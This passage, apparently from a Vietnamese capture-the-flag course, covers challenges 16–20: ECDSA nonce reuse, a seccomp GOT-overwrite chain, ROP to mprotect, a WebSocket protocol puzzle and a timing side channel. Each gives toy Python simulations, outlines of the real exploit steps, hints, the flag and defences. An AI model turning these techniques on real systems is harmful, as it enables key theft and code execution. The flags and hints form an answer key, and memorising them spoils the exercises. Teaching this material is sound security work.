- Khai thác nonce lặp lại để giải khóa riêng
- Tính d từ hai chữ ký

# CTF-16 — ECDSA Biased/Repeated Nonce

## Lý thuyết
ECDSA: `s = k^{-1}(z + r*d) mod n`. Nonce `k` phải ngẫu nhiên & duy nhất. Nếu
**dùng lại k** cho hai thông điệp, `r` trùng và:
`k = (z1 - z2)(s1 - s2)^{-1}`, rồi `d = (s1*k - z1) r^{-1}`. (Sony PS3 dính lỗi này.)

## Khai thác (số nhỏ minh hoạ, chạy được)
```bash
python3 - <<'PY'
n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
d_true = 0xC0FFEE1234567890ABCDEF
k = 0x1337DEADBEEF                       # NONCE TAI SU DUNG (loi)
z1, z2 = 0x11111111, 0x22222222
r = 0x9999  # gia lap r = (kG).x mod n (cung k -> cung r)
s1 = (pow(k,-1,n)*(z1 + r*d_true)) % n
s2 = (pow(k,-1,n)*(z2 + r*d_true)) % n
# Tan cong:
k_rec = ((z1 - z2) * pow(s1 - s2, -1, n)) % n
d_rec = ((s1*k_rec - z1) * pow(r, -1, n)) % n
print("d khoi phuc ==", hex(d_rec), "| dung?", d_rec==d_true)
if d_rec==d_true: print("FLAG{ecdsa_nonce_reuse_recovers_private_key}")
PY
```

## Phòng thủ
Dùng nonce tất định RFC 6979 hoặc CSPRNG chất lượng; không bao giờ tái dùng k;
ưu tiên Ed25519 (nonce phái sinh từ hash của khóa + message).


**Gợi ý:**

- Nếu hai chữ ký dùng cùng k thì r giống nhau.
- k = (z1 - z2) / (s1 - s2) mod n.
- d = (s1*k - z1) / r mod n.

**Flag(s):**

- `FLAG{ecdsa_nonce_reuse_recovers_private_key}` (100 điểm) — Khôi phục khóa riêng ECDSA

---

## 17. CTF-17 Pwn: The Black Hole (seccomp + GOT overwrite)

**Lĩnh vực:** Binary Exploitation  ·  **Độ khó:** Khó  ·  **Thời gian:** 90 phút  ·  **Điểm:** 100


*Chỉ còn read/write/exit do seccomp; khai thác format string ghi đè GOT để đọc flag qua write.*


**Mục tiêu:**

- Hiểu seccomp giới hạn syscall
- Lập kế hoạch exfil chỉ với read/write
- Mô phỏng ghi đè GOT để chuyển luồng

# CTF-17 — The Black Hole

## Lý thuyết
`seccomp` chỉ cho phép `read/write/exit` → không thể `execve` lấy shell. Mục tiêu
chuyển sang **orw** (open-read-write) hoặc dùng FD đã mở để in flag. Lỗi format
string (`%n`) cho phép ghi tùy ý (vd ghi đè GOT entry để đổi luồng thực thi).

## Mô phỏng pipeline khai thác (chạy được)
```bash
python3 - <<'PY'
# Mo phong: chi co read/write/exit. Flag o FD da mo san (fd=3).
import os
flag=b"FLAG{seccomp_orw_got_overwrite_chain}"
r,w=os.pipe(); os.write(w,flag); os.close(w)        # gia lap "fd mo san chua flag"
# Khai thac: dung 'read' tu fd roi 'write' ra stdout (khong can execve)
data=os.read(r, 64)
os.write(1, b"Leaked via read+write: "+data+b"\n")
PY
```

## Lý thuyết khai thác thật (tham khảo)
1. Rò địa chỉ libc/stack qua format string (`%p`).
2. Ghi `%n` vào GOT của `exit` -> trỏ tới ROP gadget.
3. Dựng chuỗi ROP `open("flag")`, `read`, `write(1,...)`.

## Phòng thủ
Bật RELRO đầy đủ (GOT chỉ đọc), PIE+ASLR, stack canary, và format string an toàn
(`printf("%s", user)`). seccomp nên kèm kiểm soát FD và đường dẫn.


**Gợi ý:**

- Không có execve -> không spawn shell.
- Đọc flag bằng open/read/write (nếu open bị cấm, dùng FD đã mở).
- Format string %n để ghi địa chỉ.

**Flag(s):**

- `FLAG{seccomp_orw_got_overwrite_chain}` (100 điểm) — Exfil flag chỉ với read/write

---

## 18. CTF-18 Pwn: Stackless Stack (ROP + mprotect)

**Lĩnh vực:** Binary Exploitation  ·  **Độ khó:** Khó  ·  **Thời gian:** 90 phút  ·  **Điểm:** 100


*Xây chuỗi ROP gọi mprotect biến vùng nhớ thành thực thi rồi nhảy vào shellcode.*


**Mục tiêu:**

- Hiểu ROP và gadget
- Lập chuỗi gọi mprotect(addr, len, RWX)
- Mô phỏng kiểm tra tính đúng của chuỗi

# CTF-18 — Stackless Stack

## Lý thuyết
Khi không có shellcode-executable (NX bật) hoặc stack "lạ", ROP nối các "gadget"
(kết thúc bằng `ret`) để gọi `mprotect` cấp quyền `RWX` cho một trang nhớ, rồi
nhảy vào shellcode đã ghi sẵn.

## Mô phỏng "ROP VM" kiểm tra chuỗi (chạy được)
```bash
python3 - <<'PY'
PROT_RWX=7
state={"rdi":None,"rsi":None,"rdx":None,"exec_ok":False}
# Chuoi ROP do hoc vien dung (pop gadgets + goi mprotect):
chain=[("pop_rdi",0x400000),("pop_rsi",0x1000),("pop_rdx",PROT_RWX),("call_mprotect",)]
for g in chain:
    if g[0]=="pop_rdi": state["rdi"]=g[1]
    elif g[0]=="pop_rsi": state["rsi"]=g[1]
    elif g[0]=="pop_rdx": state["rdx"]=g[1]
    elif g[0]=="call_mprotect":
        if state["rdx"]==PROT_RWX and state["rdi"] and state["rsi"]:
            state["exec_ok"]=True
print("Trang nho RWX?", state["exec_ok"])
if state["exec_ok"]: print("FLAG{rop_mprotect_rwx_then_jump_shellcode}")
PY
```

## Phòng thủ
Bật NX + full RELRO + PIE/ASLR; CFI/CET (shadow stack, IBT); tránh gadget hữu ích;
kiểm soát kích thước ghi (bounds check) để chặn tràn ban đầu.


**Gợi ý:**

- Cần gadget pop rdi/rsi/rdx; ret.
- mprotect(page, size, 7) -> RWX.
- Sau đó jmp tới shellcode đã ghi.

**Flag(s):**

- `FLAG{rop_mprotect_rwx_then_jump_shellcode}` (100 điểm) — Dựng ROP chain hợp lệ gọi mprotect

---

## 19. CTF-19 Web: WebSocket Hell (thứ tự Fibonacci)

**Lĩnh vực:** Web Security  ·  **Độ khó:** Trung bình  ·  **Thời gian:** 50 phút  ·  **Điểm:** 100


*Server WS chỉ trả flag khi nhận chuỗi message theo đúng thứ tự Fibonacci, đủ nhanh.*


**Mục tiêu:**

- Hiểu giao thức tùy biến trên WebSocket
- Sinh dãy Fibonacci và gửi đúng thứ tự
- Tự động hóa tương tác

# CTF-19 — WebSocket Hell

## Lý thuyết
Nhiều dịch vụ realtime đặt luật giao thức riêng trên WebSocket. Ở đây server chỉ
chấp nhận nếu chuỗi message khớp dãy **Fibonacci** và được gửi đủ nhanh — buộc ta
tự động hóa thay vì thao tác tay.

## Khai thác (mô phỏng server WS)
```bash
python3 - <<'PY'
def server(messages):
    a,b=0,1
    for i,m in enumerate(messages):
        if m!=a: return f"Sai o buoc {i}: can {a}, nhan {m}"
        a,b=b,a+b
    return "FLAG{websocket_fibonacci_protocol_solved}" if len(messages)>=15 else "Chua du dai"
# Client tu sinh dung day va gui:
seq=[]; a,b=0,1
for _ in range(20): seq.append(a); a,b=b,a+b
print(server(seq))
PY
```

## Phòng thủ
Xác thực & rate-limit message; tránh luật bảo mật dựa trên "khó tự động hóa";
kiểm tra phiên/nguồn gốc (Origin) và áp dụng quyền cho từng hành động.


**Gợi ý:**

- Server kiểm tra message[i] == fib(i).
- Sinh trước dãy rồi gửi tuần tự.
- Tốc độ: dùng vòng lặp chặt/đa luồng.

**Flag(s):**

- `FLAG{websocket_fibonacci_protocol_solved}` (100 điểm) — Gửi đúng dãy Fibonacci

---

## 20. CTF-20 Pwn: The Silent Exploit (timing side-channel)

**Lĩnh vực:** Binary Exploitation  ·  **Độ khó:** Khó  ·  **Thời gian:** 75 phút  ·  **Điểm:** 100


*So sánh chuỗi không hằng số làm rò rỉ flag qua thời gian phản hồi từng ký tự.*


**Mục tiêu:**

- Hiểu non-constant-time comparison
- Đo thời gian để suy luận từng ký tự đúng
- Khôi phục toàn bộ flag

# CTF-20 — The Silent Exploit

## Lý thuyết
Hàm so sánh `==` dừng ngay khi gặp byte khác nhau → đúng càng nhiều tiền tố,
thời gian càng lâu. Đo timing rò rỉ flag từng ký tự (timing attack) — kể cả khi
chương trình "im lặng" (không in gì).

## Khai thác (oracle timing mô phỏng, tất định)
```bash
python3 - <<'PY'
import string
SECRET="FLAG{timing_attack_leaks_secret_byte}"
ALPHA=string.ascii_letters+string.digits+"{}_"
def oracle_time(guess):                 # thoi gian ~ so ky tu dung dau
    t=0
    for a,b in zip(guess,SECRET):
        if a!=b: break
        t+=1
    return t                             # cang lon = cang dung nhieu
rec=""
while len(rec)<len(SECRET):
    best=max(ALPHA, key=lambda c: oracle_time(rec+c+"\x00"))
    rec+=best
print(rec)
PY
```

## Phòng thủ
Dùng so sánh **constant-time** (`hmac.compare_digest`); so sánh hash thay vì giá trị
thô; thêm nhiễu/đệm không đủ — phải loại bỏ phụ thuộc dữ liệu trong nhánh.


**Gợi ý:**

- So sánh dừng ở ký tự sai đầu tiên -> đúng nhiều = lâu hơn.
- Đo nhiều lần, lấy trung vị để giảm nhiễu.
- Khôi phục tham lam từng ký tự.

**Flag(s):**

- `FLAG{timing_attack_leaks_secret_byte}` (100 điểm) — Khôi phục flag qua timing

---

